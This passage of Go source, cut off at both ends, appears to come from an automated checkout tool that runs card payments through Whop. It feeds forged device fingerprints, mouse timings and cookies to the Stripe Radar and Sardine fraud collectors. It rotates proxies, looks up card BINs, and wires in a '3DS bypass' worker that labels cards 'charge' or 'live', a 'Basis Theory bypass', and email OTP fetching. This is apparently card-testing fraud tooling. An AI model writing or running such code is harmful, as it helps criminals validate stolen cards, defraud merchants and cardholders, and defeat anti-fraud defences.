	muid := c.jar.get("whop.com", "__stripe_mid")
	if muid == "" {
		muid = tokenHex(21)
	}
	sid := c.jar.get("whop.com", "__stripe_sid")
	if sid == "" {
		sid = tokenHex(21)
	}
	guid := tokenHex(21)
	screenStr := fmt.Sprintf("%dw_%dh_%dd_%sr", id.ScreenWidth, id.ScreenHeight, id.ColorDepth, pyFloatG(id.DevicePixelRatio))
	tzStr := "-5"
	if f, err := strconv.ParseFloat(browserTZWest, 64); err == nil {
		tzStr = pyFloatG(-f / 60.0)
	}
	platform := "Win32"
	if id.IsMobile {
		platform = "Linux armv8l"
	}
	lang := language
	if lang == "" {
		lang = "en-US"
	}
	payloadJSON := `{` +
		`"muid":` + jcompact(muid) + `,` +
		`"guid":` + jcompact(guid) + `,` +
		`"sid":` + jcompact(sid) + `,` +
		`"url":` + jcompact(checkoutURL) + `,` +
		`"title":"Whop","referrer":"","version":6,` +
		`"ua":` + jcompact(id.UserAgent) + `,` +
		`"language":` + jcompact(lang+",en") + `,` +
		`"platform":` + jcompact(platform) + `,` +
		`"screen":` + jcompact(screenStr) + `,` +
		`"tz":` + jcompact(tzStr) + `,` +
		`"storage":"sessionStorage-enabled, localStorage-enabled",` +
		`"pdf_plugins":"PDF Viewer, Chrome PDF Viewer, Chromium PDF Viewer, Microsoft Edge PDF Viewer, WebKit built-in PDF",` +
		`"preview":false,` +
		`"canvas":` + jcompact(radarBitstring(id)) + `}`
	headers := map[string]string{
		"accept":         "*/*",
		"content-type":   "application/x-www-form-urlencoded",
		"origin":         "https://js.stripe.com",
		"referer":        "https://js.stripe.com/",
		"sec-fetch-dest": "empty", "sec-fetch-mode": "cors", "sec-fetch-site": "same-site",
	}
	resp, err := c.postRaw(ctx, stripeMHost, headers, []byte(base64.StdEncoding.EncodeToString([]byte(payloadJSON))), 10*time.Second)
	if err != nil {
		r.logf("Stripe Radar failed: %s", trunc(err.Error(), 80))
	} else {
		if data, ok := resp.jsonMap(); ok {
			if nm := strField(data, "muid"); nm != "" {
				c.jar.set("__stripe_mid", nm, ".whop.com", "/")
			}
			if ns := strField(data, "sid"); ns != "" {
				c.jar.set("__stripe_sid", ns, ".whop.com", "/")
			}
		}
		r.lineOK("Stripe Radar", strconv.Itoa(resp.status))
	}
	// Mouse-timings telemetry (track action, source mouse-timings-10-v2).
	tmuid := c.jar.get("whop.com", "__stripe_mid")
	if tmuid == "" {
		tmuid = muid
	}
	tsid := c.jar.get("whop.com", "__stripe_sid")
	if tsid == "" {
		tsid = sid
	}
	trackJSON := jcompact(map[string]any{
		"action": "track",
		"payload": map[string]any{
			"muid": tmuid, "sid": tsid, "url": checkoutURL,
			"source": "mouse-timings-10-v2", "data": mouseTimings(), "version": 6,
		},
	})
	if _, err := c.postRaw(ctx, stripeMHost, headers, []byte(base64.StdEncoding.EncodeToString([]byte(trackJSON))), 10*time.Second); err == nil {
		r.lineInfo("Mouse timings sent")
	}
}

// fireFraudCollectors sends every collector request in the reference order.
func (r *whopRun) fireFraudCollectors(ctx context.Context, c *whopClient, ssk, checkoutURL string, id *identity, acceptLanguage, tzName string, tzOffsetMin int, language string) {
	r.fireSardineBeacon(ctx, c, ssk, checkoutURL)
	// Sardine /v1/events — the gzip+XOR collector POST, mints deviceToken.
	r.postSardineEvents(ctx, c, ssk, checkoutURL, id, tzName, tzOffsetMin, language, c.jar.get("sardine.ai", "_immortal|deviceToken"))
	r.fireStripeRadarBeacon(ctx, c, id, checkoutURL, language, tzOffsetMin, r.browserTZWest)
	// Load Stripe.js (a real browser always fetches this on checkout).
	if _, err := c.get(ctx, "https://js.stripe.com/basil/stripe.js", map[string]string{
		"accept": "*/*", "sec-fetch-dest": "script", "sec-fetch-mode": "no-cors", "sec-fetch-site": "cross-site",
	}, 10*time.Second); err == nil {
		r.lineInfo("Stripe.js loaded")
	}
	// Sardine DNS probe: resolve <k001>.d.sardine.ai via the OS resolver (same
	// as the reference: not through the proxy).
	go func(tok string) {
		name := tok
		if name == "" {
			name = tokenHex(10)
		}
		ctxTimeout, cancel := context.WithTimeout(context.Background(), 5*time.Second)
		defer cancel()
		_, _ = net.DefaultResolver.LookupHost(ctxTimeout, name+"."+sardineDNSDomain)
	}(id.SardineDNSToken)
	// Stripe analytics beacon (q.stripe.com).
	_, _ = c.get(ctx, "https://q.stripe.com?event=page_load", map[string]string{
		"accept": "image/avif,image/webp,image/*,*/*;q=0.8", "sec-fetch-dest": "image",
		"sec-fetch-mode": "no-cors", "sec-fetch-site": "cross-site",
	}, 5*time.Second)
	// Feature gates.
	_, _ = c.get(ctx, "https://whop.com/core/api/flags/feature_gate/checkout_apple_pay_web_component/", map[string]string{
		"accept": "application/json", "sec-fetch-dest": "empty", "sec-fetch-mode": "cors", "sec-fetch-site": "same-origin",
	}, 5*time.Second)
	// Segment analytics: fire the CDN load and pre-seed the anonymous cookies.
	if c.jar.get("whop.com", "ajs_anonymous_id") == "" {
		_, _ = c.get(ctx, "https://segcdn.whop.com/analytics.js/v1/None/analytics.min.js", map[string]string{
			"accept": "*/*", "sec-fetch-dest": "script", "sec-fetch-mode": "no-cors", "sec-fetch-site": "cross-site",
		}, 10*time.Second)
		c.jar.set("ajs_anonymous_id", id.AnonymousID, ".whop.com", "/")
	}
	if c.jar.get("whop.com", "whop_anonymous_id") == "" {
		c.jar.set("whop_anonymous_id", id.AnonymousID, ".whop.com", "/")
	}
}

// skippedWSSBiometrics documents the one collector step the stdlib cannot do.
func (r *whopRun) skippedWSSBiometrics() {
	r.lineInfo("Biometrics stream skipped — no WebSocket client in stdlib")
}

// ── Run configuration and orchestration (reference run_checkout, L4984-6452) ─

type bypass3DSData struct {
	Source    string
	ServerTID string
	PK        string
	PIID      string
	Secret    string
	UA        string
	Lang      string
	TZ        string
}

// Bypass3DSFunc is the external stripe_co.bypass_3ds_co worker. Returns the
// worker status ("charge" | "live" | anything else) and message.
type Bypass3DSFunc func(ctx context.Context, d bypass3DSData) (status, msg string, err error)

// OTPMessage is one inbox entry handed to the 2FA handler.
type OTPMessage struct {
	From      string
	Subject   string
	MessageID string
}

// OTPFetcher polls the email inbox; BodyFetcher optionally fetches one message
// body by id (each id is fetched at most once per run).
type OTPFetcher func(email string) ([]OTPMessage, error)
type OTPBodyFetcher func(messageID string) (string, error)

type runConfig struct {
	Checkout   string
	Card       card
	Email      string
	Proxy      *url.URL
	ProxyRaw   string
	Debug      bool
	PollBudget float64
	FillMin    float64
	FillMax    float64
	APIVersion string
	BTKey      string
	WhopBuild  string
	StripePK   string
	DeviceKey  string
	Identity   *identity
	// Bin is the pre-resolved BIN record (step 02). When empty run() looks it
	// up itself so direct callers still work.
	Bin binInfo
	// Egress is the selected proxy's ipinfo result (step 03), for display.
	Egress *proxyCheckResult
	// RotateProxy, when set, may return the next healthy proxy after an
	// initial transport failure before the checkout session exists.
	RotateProxy func(used *url.URL) *url.URL

	// Optional external integrations (see FLOW_SPEC §6).
	Bypass3DS      Bypass3DSFunc
	OTPFetcher     OTPFetcher
	OTPBodyFetcher OTPBodyFetcher

	// BTBypass is the Dot-Bypasser Basis Theory bypass (always enabled by default,
	// no BIN spec; CVC always kept).
	BTBypass btBypassConfig
}

type whopRun struct {
	cfg              *runConfig
	emit             func(string)
	out              io.Writer
	ids              *deviceStore
	ch               *challengeState
	challengeEnabled bool
	browserTZWest    string
	amountStr        string
	amountVal        float64
	amountCur        string
	debug            bool
	bin              binInfo
	egress           *proxyCheckResult
	btLast           *btBypassSummary
}

func (r *whopRun) isDebug() bool { return r.debug || (r.cfg != nil && r.cfg.Debug) }

// logf emits a progress line through the step log. In the new monochrome UI
// plain progress lines are suppressed in normal mode (the numbered sections
// and tagged rows already say what happened); debug mode shows them prefixed
// with [DEBUG] so the full trace remains available without cluttering the
// concise run.
func (r *whopRun) logf(format string, a ...any) {
	if !r.isDebug() {
		return
	}
	msg := strings.ReplaceAll(fmt.Sprintf(format, a...), "\n", " ")
	r.printLine("  " + tagDebug + "  " + msg)
}

// debugf writes a [DEBUG] line only when debug mode is on. It is the single
// gate for verbose diagnostics; PAN/CVC must never be passed to it.
func (r *whopRun) debugf(format string, a ...any) {
	if !r.isDebug() {
		return
	}
	msg := strings.ReplaceAll(fmt.Sprintf(format, a...), "\n", " ")
	r.printLine("  " + tagDebug + "  " + msg)
}

func (r *whopRun) printLine(s string) {
	if r.out != nil {
		fmt.Fprintln(r.out, s)
	}
}

// logDeclineRaw emits an always-on [INFO] line carrying a raw decline response
// body, so host logs (e.g. Render) capture the exact reject reason even when
// debug mode is off. Never pass PAN/CVC — decline bodies are server text.
func (r *whopRun) logDeclineRaw(source string, body string) {
	if r.out == nil {
		return
	}
	b := strings.TrimSpace(body)
	if b == "" {
		return
	}
	r.printLine("  " + tagInfo + "  Decline raw (" + source + "): " + truncRunes(b, 1200))
}

// section opens a numbered runtime step (01–12).
func (r *whopRun) section(n int, title string) {
	r.printLine("")
	r.printLine(uiRule(fmt.Sprintf("%02d · %s", n, title)))
}

func (r *whopRun) lineOK(label, detail string) {
	uiRow(r.out, tagOK, label, detail)
}

func (r *whopRun) lineWarn(text string) {
	if r.out != nil {
		fmt.Fprintf(r.out, "  %s  %s\n", tagWarn, text)
	}
}

func (r *whopRun) lineInfo(text string) {
	if r.out != nil {
		fmt.Fprintf(r.out, "  %s  %s\n", tagInfo, text)
	}
}

func (r *whopRun) lineFail(text string) {
	if r.out != nil {
		fmt.Fprintf(r.out, "  %s  %s\n", tagFail, text)
	}
}

func (r *whopRun) lineStep(label string, code int) {
	tag := tagFail
	if code >= 200 && code < 300 {
		tag = tagOK
	}
	uiRow(r.out, tag, label, strconv.Itoa(code))
}

func (r *whopRun) lineOutcome(label string, code int, kind, detail string) {
	tag := outcomeTags[kind]
	if tag == "" {
		tag = tagWarn
	}
	r.printLine(fmt.Sprintf("  %s  %s  %d  %s", tag, padRight(label, 11), code, detail))
}

// envFloat reads a float64 env var with default, clamped to [lo, hi].
func envFloat(name string, def, lo, hi float64) float64 {
	raw := strings.TrimSpace(os.Getenv(name))
	if raw == "" {
		return def
	}
	f, err := strconv.ParseFloat(raw, 64)
	if err != nil {
		return def
	}
	if f < lo {
		return lo
	}
	if f > hi {
		return hi
	}
	return f
}

func truncRunes(s string, n int) string {
	if len(s) <= n {
		return s
	}
	r := []rune(s)
	if len(r) <= n {
		return s
	}
	return string(r[:n])
}

// bodySnip200 mirrors Python's text[:200] on ASCII-ish API bodies.
func bodySnip(s string, n int) string { return truncRunes(s, n) }

// ── Action handlers (confirm_price / 3DS / OTP) ─────────────────────────────

type handlerResult struct {
	handled  bool
	terminal bool
	kind     string
	detail   string
}

type runCtx struct {
	r             *whopRun
	ctx           context.Context
	session       *whopClient
	cfg           *runConfig
	apiVersion    string
	build         string
	checkoutAPI   string
	sessionSecret string
	ssk           string
	baseHeaders   map[string]string
	submitHeaders map[string]string
	id            *identity
	language      string
	browserTD     string
	stripePK      string // cached publishable key learned mid-run
	apiGet        func() (*httpResp, error)
	yuno          *yuno3DSState // last Yuno redirect 3DS run (debug/outcome)
	// Yuno/ACS polling bounds; zero values use the built-in defaults. Tests
	// shorten these so timeout paths stay fast.
	yunoVerifyWait  time.Duration
	yunoVerifyEvery time.Duration
	yunoFinalWait   time.Duration
	yunoFinalEvery  time.Duration
}

// findPK mirrors _find_pk (L5958-5984).
func findPK(bodies ...map[string]any) string {
	for _, body := range bodies {
		if body == nil {
			continue
		}
		if na, ok := body["next_action"].(map[string]any); ok {
			if pk := firstStr(na, "publishable_key", "pk"); pk != "" {
				return pk
			}
		}
		if ad, ok := body["action_data"].(map[string]any); ok {
			if pk := firstStr(ad, "publishable_key", "pk"); pk != "" {
				return pk
			}
		}
		if pay, ok := body["payment"].(map[string]any); ok {
			if pk := firstStr(pay, "publishable_key", "stripe_publishable_key"); pk != "" {
				return pk
			}
		}
		for _, pv := range asSlice(body["processors"]) {
			proc, ok := pv.(map[string]any)
			if !ok {
				continue
			}
			if pc, ok := proc["processor_config"].(map[string]any); ok {
				if pk := firstStr(pc, "publishable_key", "stripe_publishable_key"); pk != "" {
					return pk
				}
			}
		}
	}
	return ""
}

func firstStr(m map[string]any, keys ...string) string {
	for _, k := range keys {
		if s, ok := rawStrField(m, k); ok && s != "" {
			return s
		}
	}
	return ""
}

var reStripePK = regexp.MustCompile(`pk_(?:live|test)_[A-Za-z0-9]{20,}`)

// handleConfirmPrice mirrors _handle_confirm_price (L5908-5942).
func (rc *runCtx) handleConfirmPrice(poll *httpResp) handlerResult {
	data, ok := poll.jsonMap()
	if !ok {
		return handlerResult{}
	}
	action := lower(data["action"])
	naType := lower(asMap(data["next_action"])["type"])
	if action != "confirm_price" && naType != "confirm_price" {
		return handlerResult{}
	}
	taxValue := 0.0
	breakdown := asMap(asMap(asMap(data["quote"])["breakdown"]))
	for _, av := range asSlice(breakdown["adjustments"]) {
		adj, ok := av.(map[string]any)
		if !ok {
			continue
		}
		if lower(adj["kind"]) != "tax" {
			continue
		}
		amt := asMap(adj["amount"])["amount"]
		if f, ok := asNumber(amt); ok {
			taxValue = f
		} else {
			// Python: float((adj.get('amount') or {}).get('amount') or 0)
			// raises on garbage inside try → tax_value = 0.
			taxValue = 0
		}
	}
	rc.r.debugf("Confirm price (tax=%s)…", pyStr(taxValue))
	h := mergeHeaders(rc.submitHeaders, buildTelemetryHeaders(rc.build))
	body := []byte(`{"tax":` + jcompact(taxValue) + `,"complete":true}`)
	cr, err := rc.session.patchRaw(rc.ctx, orderedQuery(rc.checkoutAPI, "client_secret", rc.sessionSecret), h, body, submitTimeout)
	if err != nil {
		rc.r.debugf("Confirm price failed: %s", truncRunes(err.Error(), 80))
	} else {
		rc.r.debugf("Confirm price → HTTP %d", cr.status)
	}
	return handlerResult{handled: true}
}

// ── Yuno redirect 3DS2 (Whop → Yuno → Checkout.com → issuer ACS) ───────────
//
// Port of the flow validated in E:\dot\deeper\python-3ds\python_3ds.py
// (whop payment status → Yuno hosted page → checkout-info → payment →
//  complete/3ds → THREE_D_SECURE_REDIRECT_URL → Checkout.com interceptor →
//  CReq → ACS → CRes/verify/return chain). Everything here is standard 3DS2
// protocol; no challenge (AirKey/OTP/passkey) is ever bypassed or fabricated.
// Base URLs are package vars so tests can point them at httptest servers.

var (
	yunoCheckoutOrigin = "https://checkout.y.uno"
	yunoProdBase       = "https://prod.y.uno"
	yunoAPIBase        = "https://api.y.uno"
	yunoRedirectOrigin = "https://sdk-3ds.y.uno"
	ckoAPIOrigin       = "https://api.checkout.com"
	yunoAPIHeadersVer  = "14.0.42"
	yunoAPIExternalVer = "1.10.41"
	yunoDefaultVerify  = 18 * time.Second
	yunoDefaultEvery   = 2 * time.Second
	yunoDefaultFinalW  = 12 * time.Second
	yunoDefaultFinalEv = 3 * time.Second
	yunoReturnHopLimit = 8
	ckoBrowserAccept   = "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"
	yunoBrowserAccept  = "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"
)

// yuno3DSState records what the Yuno/ACS traversal learned about this run.
type yuno3DSState struct {
	YunoURL         string
	PageSession     string
	CheckoutSession string
	publicKey       string
	ProviderAction  string
	YunoStatus      string
	YunoSubStatus   string
	ResponseCode    string
	InitURL         string
	SuccessURL      string
	ErrorURL        string
	CKOSessionID    string
	CKOTxID         string
	ACSURL          string
	ACSTransID      string
	VerifyURL       string
	CorrelationID   string
	CREQLen         int
	ACSHTTP         int
	ACSContentType  string
	ACSBytes        int
	ACSHTMLTitle    string
	ACSHeadline     string
	ChallengeType   string
	ChallengeDetail string
	ChallengeData   map[string]any
	Contacts        []any
	PrestoOffered   bool
	OTPOffered      bool
	PasskeyOffered  bool
	MAVOffered      bool
	QRCodeLink      string
	DetailsMerchant string
	DetailsAmount   string
	DetailsCard     string
	CResTransStatus string
	VerifyStatus    string
	VerifyBody      string
	ReturnHops      []string
	ArtifactPrefix  string
	FinalYunoStatus string
	FinalYunoSub    string
	FinalTxCode     string
	FinalWhopStatus string
	// Debug captures (populated only in debug mode).
	CKOPageHTML string
	CReqJSON    string
	ACSPageBody string
}

// yunoIsYunoHost reports whether host is checkout.y.uno (or a subdomain).
func yunoIsYunoHost(host string) bool {
	h := strings.ToLower(strings.TrimSuffix(host, "."))
	return h == "checkout.y.uno" || strings.HasSuffix(h, ".checkout.y.uno")
}

// yunoIsYunoURL reports whether raw is a web URL on the Yuno hosted checkout.
// Anything unparseable or on another host is not Yuno (no substring guesses).
func yunoIsYunoURL(raw string) bool {
	u, err := url.Parse(strings.TrimSpace(raw))
	if err != nil || !u.IsAbs() || u.Host == "" {
		return false
	}
	if sch := strings.ToLower(u.Scheme); sch != "https" && sch != "http" {
		return false
	}
	return yunoIsYunoHost(u.Hostname())
}

// parseYunoRedirect inspects a next_action. Returns the redirect URL and
// whether the redirect targets Yuno's hosted checkout.
func parseYunoRedirect(na map[string]any) (redirectURL string, isYuno bool) {
	if lower(na["type"]) != "redirect" {
		return "", false
	}
	data := asMap(na["data"])
	raw := strings.TrimSpace(firstStr(data, "url", "redirect_url", "redirectUrl"))
	if raw == "" {
		raw = strings.TrimSpace(firstStr(na, "url"))
	}
	if raw == "" {
		return "", false
	}
	return raw, yunoIsYunoURL(raw)
}

// extractYunoPageSession pulls the ?session= UUID out of a checkout.y.uno URL.
func extractYunoPageSession(rawURL string) string {
	u, err := url.Parse(strings.TrimSpace(rawURL))
	if err != nil || !yunoIsYunoHost(u.Hostname()) {
		return ""
	}
	q := u.Query()
	for _, k := range []string{"session", "checkout_session", "checkoutSession"} {
		if v := strings.TrimSpace(q.Get(k)); v != "" {
			return v
		}
	}
	return ""
}

// yunoAPIHeaders matches yuno_api_headers() in python_3ds.py.
func yunoAPIHeaders(publicKey, ua string) map[string]string {
	return map[string]string{
		"accept":             "application/json",
		"origin":             yunoCheckoutOrigin,
		"referer":            yunoCheckoutOrigin + "/",
		"user-agent":         ua,
		"public-api-key":     publicKey,
		"x-version":          yunoAPIHeadersVer,
		"x-platform":         "web",
		"accept-language":    "en-US",
		"x-external-version": yunoAPIExternalVer,
	}
}

func yunoUA(rc *runCtx) string {
	if rc != nil && rc.id != nil && rc.id.UserAgent != "" {
		return rc.id.UserAgent
	}
	return chromeUA
}

func yunoTimeout(rc *runCtx, override, def time.Duration) time.Duration {
	if rc != nil && override > 0 {
		return override
	}
	return def
}

// yunoGet / yunoPost send through the run's session (selected proxy +
// hardened transport + shared cookie jar) when present, else a hardened plain
// client on the configured proxy.
func (rc *runCtx) yunoDo(method, rawURL string, headers map[string]string, body []byte, timeout time.Duration, noRedirect bool) (*httpResp, error) {
	h := mergeHeaders(map[string]string{"user-agent": yunoUA(rc), "accept-language": "en-US,en;q=0.9"}, headers)
	if body != nil {
		if _, hasCT := h["content-type"]; !hasCT {
			h["content-type"] = "application/json"
		}
	}
	if rc.session != nil {
		return rc.session.do(rc.ctx, reqOpts{method: method, url: rawURL, headers: h, body: body, timeout: timeout, noRedirect: noRedirect})
	}
	if rawURL == "" {
		return nil, fmt.Errorf("empty URL")
	}
	var proxy *url.URL
	if rc.cfg != nil {
		proxy = rc.cfg.Proxy
	}
	// No run session (unit contexts): mirror whopClient.do — the run's proxy,
	// no default browser headers, no auto-redirect when the caller asked for
	// the first 3xx, and a 32 MiB body cap.
	tr := newHardenedTransport(proxy)
	cli := &http.Client{Transport: tr}
	if noRedirect {
		cli.CheckRedirect = func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		}
	}
	cctx, cancel := context.WithTimeout(rc.ctx, timeout)
	defer cancel()
	var rdr io.Reader
	if body != nil {
		rdr = bytes.NewReader(body)
	}
	req, err := http.NewRequestWithContext(cctx, method, rawURL, rdr)
	if err != nil {
		return nil, err
	}
	for k, v := range h {
		req.Header.Set(k, v)
	}
	resp, err := cli.Do(req)
	if err != nil {
		return nil, fmt.Errorf("%s", scrubCreds(err.Error()))
	}
	defer resp.Body.Close()
	data, rerr := io.ReadAll(io.LimitReader(resp.Body, 32<<20))
	if rerr != nil {
		return nil, rerr
	}
	return &httpResp{status: resp.StatusCode, text: string(data), header: resp.Header}, nil
}

// writeYunoArtifact saves a debug capture under <dataDir>/yuno-3ds/. Failures
// are ignored (capture is best-effort, never breaks the flow).
func writeYunoArtifact(name string, data []byte) string {
	dir := filepath.Join(dataDir(), "yuno-3ds")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return ""
	}
	p := filepath.Join(dir, name)
	if err := os.WriteFile(p, data, 0o644); err != nil {
		return ""
	}
	return p
}

// yunoTransactions extracts the transaction object from a Yuno payment body.
// Yuno returns `transactions` as an object for cards, but other providers
// return an array or a map keyed by id; accept all three (first 3DS/card
// transaction wins, else the first entry).
func yunoTransactions(pay map[string]any) map[string]any {
	v, ok := pay["transactions"]
	if !ok || v == nil {
		return map[string]any{}
	}
	var list []map[string]any
	switch t := v.(type) {
	case map[string]any:
		if _, hasProvider := t["provider"]; hasProvider || t["status"] != nil || t["type"] != nil || t["id"] != nil {
			return t
		}
		// Map keyed by transaction id (deterministic order).
		keys := make([]string, 0, len(t))
		for k := range t {
			keys = append(keys, k)
		}
		sort.Strings(keys)
		for _, k := range keys {
			if m, ok := t[k].(map[string]any); ok {
				list = append(list, m)
			}
		}
	case []any:
		for _, e := range t {
			if m, ok := e.(map[string]any); ok {
				list = append(list, m)
			}
		}
	default:
		return map[string]any{}
	}
	for _, m := range list {
		if strings.Contains(lower(m["type"]), "three_d_secure") || asMap(m["provider"])["action"] != nil {
			return m
		}
	}
	if len(list) > 0 {
		return list[0]
	}
	return map[string]any{}
}

// yunoThreeDSRedirect finds the three_d_secure_redirect block regardless of
// whether it sits on the transaction's provider, the transaction itself, or
// one level deeper.
func yunoThreeDSRedirect(tx map[string]any) map[string]any {
	cands := []map[string]any{
		asMap(asMap(asMap(tx["provider"])["three_d_secure_redirect"])),
		asMap(tx["three_d_secure_redirect"]),
	}
	if pr := asMap(tx["provider"]); len(pr) > 0 {
		for _, k := range []string{"transaction", "payment", "data", "provider_response", "additional_data"} {
			if sub, ok := pr[k].(map[string]any); ok {
				cands = append(cands, asMap(sub["three_d_secure_redirect"]))
			}
		}
	}
	for _, k := range []string{"transaction", "payment", "data"} {
		if sub, ok := tx[k].(map[string]any); ok {
			cands = append(cands, asMap(sub["three_d_secure_redirect"]))
		}
	}
	for _, c := range cands {
		if len(c) > 0 && firstStr(c, "init_url", "success_url", "error_url", "session_jwt") != "" {
			return c
		}
	}
	if pr := asMap(tx["provider"]); len(pr) > 0 {
		return asMap(pr["three_d_secure_redirect"])
	}
	return map[string]any{}
}

// yunoPaymentAction returns the provider action, falling back to the
// redirect block when the provider key is named differently.
func yunoPaymentAction(pay map[string]any) (action, responseCode string) {
	tx := yunoTransactions(pay)
	pr := asMap(tx["provider"])
	action = strings.ToUpper(strField(pr, "action"))
	if action == "" {
		action = strings.ToUpper(strField(pay, "action"))
	}
	responseCode = strings.ToUpper(strField(tx, "response_code"))
	if responseCode == "" {
		responseCode = strings.ToUpper(strField(pay, "response_code"))
	}
	if action == "" {
		tr := yunoThreeDSRedirect(tx)
		if firstStr(tr, "init_url", "session_jwt") != "" {
			return "THREE_D_SECURE_REDIRECT_URL", responseCode
		}
	}
	return action, responseCode
}

// yunoStatusTerminal classifies a Yuno payment status. HOLD/RESERVED counts
// as approved-ish; anything that is not PENDING and reads as a final
// non-success state is a decline.
func yunoStatusIsPending(s string) bool {
	u := strings.ToUpper(strings.TrimSpace(s))
	return u == "" || u == "PENDING" || u == "CREATED" || u == "PROCESSING"
}

func yunoStatusIsFailure(s string) bool {
	switch strings.ToUpper(strings.TrimSpace(s)) {
	case "DECLINED", "REJECTED", "CANCELLED", "CANCELED", "FAILED", "ERROR", "EXPIRED", "VOIDED":
		return true
	}
	return false
}

// ── Checkout.com 3DS2 Challenge parser ──────────────────────────────────────

type ckoConfig struct {
	TransactionID      string
	AcsTransID         string
	SessionID          string
	CorrelationID      string
	Status             string
	Scheme             string
	ProtocolVersion    string
	ThreeDSMethodURL   string
	StatusReason       string
	ResponseCode       string
	ACSURL             string
	AuthenticationPlat string
	VerifyURL          string
	BaseURL            string
	LongVerifyURL      string
	RetryFrequency     string
	MaximumTries       string
	CReq               string
	ChallengeTXID      string
	ChallengeMode      string
	PageTitle          string
	SuccessURL         string
	FailureURL         string
}

var (
	reHTMLTitle = regexp.MustCompile(`(?is)<title[^>]*>(.*?)</title>`)
	reFormTag   = regexp.MustCompile(`(?is)<form\b[^>]*>.*?</form>`)
	reFormOpen  = regexp.MustCompile(`(?is)<form\b[^>]*>`)
	reInputTag  = regexp.MustCompile(`(?is)<(input|select|textarea)\b[^>]*>`)
	reTagAttr   = regexp.MustCompile(`(?i)([a-zA-Z_:][-a-zA-Z0-9_:.]*)\s*=\s*(?:"([^"]*)"|'([^']*)')`)

	reChallengeCall = regexp.MustCompile(`(?s)get3ds2ChallengeStatus\s*\(`)
	reCreqAny       = regexp.MustCompile(`(?i)(?:creq|creqB64|cReq)\s*:\s*['"]([A-Za-z0-9_\-+/=]{16,})['"]`)
	reACSUrlAny     = regexp.MustCompile(`(?i)acsUrl\s*:\s*['"](https?://[^'"]+)['"]`)
)

// parseJSStringFields extracts `key: 'value'` / `key: "value"` string fields
// from a JS object/argument list (single-line or pretty printed).
func parseJSStringFields(src string) map[string]string {
	out := map[string]string{}
	re := regexp.MustCompile(`([A-Za-z_][A-Za-z0-9_]*)\s*:\s*(?:'([^']*)'|"([^"]*)")`)
	for _, m := range re.FindAllStringSubmatch(src, -1) {
		if m[2] != "" || m[3] != "" {
			if _, seen := out[m[1]]; !seen {
				out[m[1]] = m[2] + m[3]
			}
		}
	}
	return out
}

// parseJSNumericFields extracts `key: 123` numeric fields.
func parseJSNumericFields(src string) map[string]string {
	out := map[string]string{}
	re := regexp.MustCompile(`([A-Za-z_][A-Za-z0-9_]*)\s*:\s*([0-9]+)\b`)
	for _, m := range re.FindAllStringSubmatch(src, -1) {
		if _, seen := out[m[1]]; !seen {
			out[m[1]] = m[2]
		}
	}
	return out
}

// parseCKOChallenge extracts the CKO3DS.configure({...}) fields and the
// get3ds2ChallengeStatus(...) CReq/ACS arguments from the Checkout.com
// sessions-interceptor "3DS2 Challenge" page.
func parseCKOChallenge(text string) ckoConfig {
	var cfg ckoConfig
	if m := reHTMLTitle.FindStringSubmatch(text); m != nil {
		cfg.PageTitle = strings.Join(strings.Fields(m[1]), " ")
	}
	// 1. CKO3DS.configure({...}) — balanced extract: configure( { ... } )
	if idx := strings.Index(text, "CKO3DS.configure"); idx >= 0 {
		open := strings.Index(text[idx:], "{")
		if open >= 0 {
			if block := balancedJSBlock(text, idx+open, '{', '}'); block != "" {
				sf := parseJSStringFields(block)
				nf := parseJSNumericFields(block)
				cfg.TransactionID = sf["transactionId"]
				cfg.CorrelationID = sf["correlationId"]
				cfg.SessionID = sf["sessionId"]
				cfg.Status = sf["status"]
				cfg.Scheme = sf["scheme"]
				cfg.ProtocolVersion = sf["protocolVersion"]
				cfg.ThreeDSMethodURL = sf["threeDsMethodUrl"]
				cfg.StatusReason = sf["statusReason"]
				cfg.ResponseCode = sf["responseCode"]
				cfg.ACSURL = sf["acsUrl"]
				cfg.AuthenticationPlat = sf["authenticationPlatform"]
				cfg.VerifyURL = sf["verifyUrl"]
				cfg.BaseURL = sf["baseURL"]
				cfg.LongVerifyURL = sf["longVerifyUrl"]
				cfg.RetryFrequency = nf["retryFrequency"]
				cfg.MaximumTries = nf["maximumTries"]
			}
		}
	}
	// 2. get3ds2ChallengeStatus(txid, acsTransID, mode, acsUrl, methodUrl, creq, version, sid, opts, cb, corr, ...)
	if loc := reChallengeCall.FindStringIndex(text); loc != nil {
		rest := text[loc[1]:]
		// Collect the first 12 top-level arguments of the call.
		args := splitJSCallArgs(rest, 12)
		if len(args) >= 6 {
			cfg.ChallengeTXID = jsStringArg(args[0])
			if v := jsStringArg(args[1]); v != "" {
				cfg.AcsTransID = v
			}
			cfg.ChallengeMode = jsStringArg(args[2])
			if v := jsStringArg(args[3]); v != "" && cfg.ACSURL == "" {
				cfg.ACSURL = v
			}
			if v := jsStringArg(args[5]); v != "" {
				cfg.CReq = v
			}
		}
		if len(args) >= 8 {
			if v := jsStringArg(args[6]); v != "" {
				cfg.ProtocolVersion = v
			}
			if v := jsStringArg(args[7]); v != "" && cfg.SessionID == "" {
				cfg.SessionID = v
			}
		}
		if len(args) >= 9 {
			opts := args[8]
			sf := parseJSStringFields(opts)
			nf := parseJSNumericFields(opts)
			if cfg.VerifyURL == "" {
				cfg.VerifyURL = sf["verifyUrl"]
			}
			if cfg.BaseURL == "" {
				cfg.BaseURL = sf["baseURL"]
			}
			if cfg.RetryFrequency == "" {
				cfg.RetryFrequency = nf["retryFrequency"]
			}
			if cfg.MaximumTries == "" {
				cfg.MaximumTries = nf["maximumTries"]
			}
		}
		if len(args) >= 11 {
			if v := jsStringArg(args[10]); v != "" && cfg.CorrelationID == "" {
				cfg.CorrelationID = v
			}
		}
		// successUrl/failureUrl/sessionId/longVerifyUrl from the callback object.
		all := strings.Join(args[9:], " ")
		cb := parseJSStringFields(all)
		if v := cb["successUrl"]; v != "" {
			cfg.SuccessURL = v
		}
		if v := cb["failureUrl"]; v != "" {
			cfg.FailureURL = v
		}
		if cfg.LongVerifyURL == "" {
			cfg.LongVerifyURL = cb["longVerifyUrl"]
		}
		if cfg.VerifyURL == "" {
			cfg.VerifyURL = cb["verifyUrl"]
		}
		if cfg.CorrelationID == "" {
			cfg.CorrelationID = cb["correlationId"]
		}
	}
	// Fallbacks for older page layouts.
	if cfg.CReq == "" {
		if m := reCreqAny.FindStringSubmatch(text); m != nil {
			cfg.CReq = m[1]
		}
	}
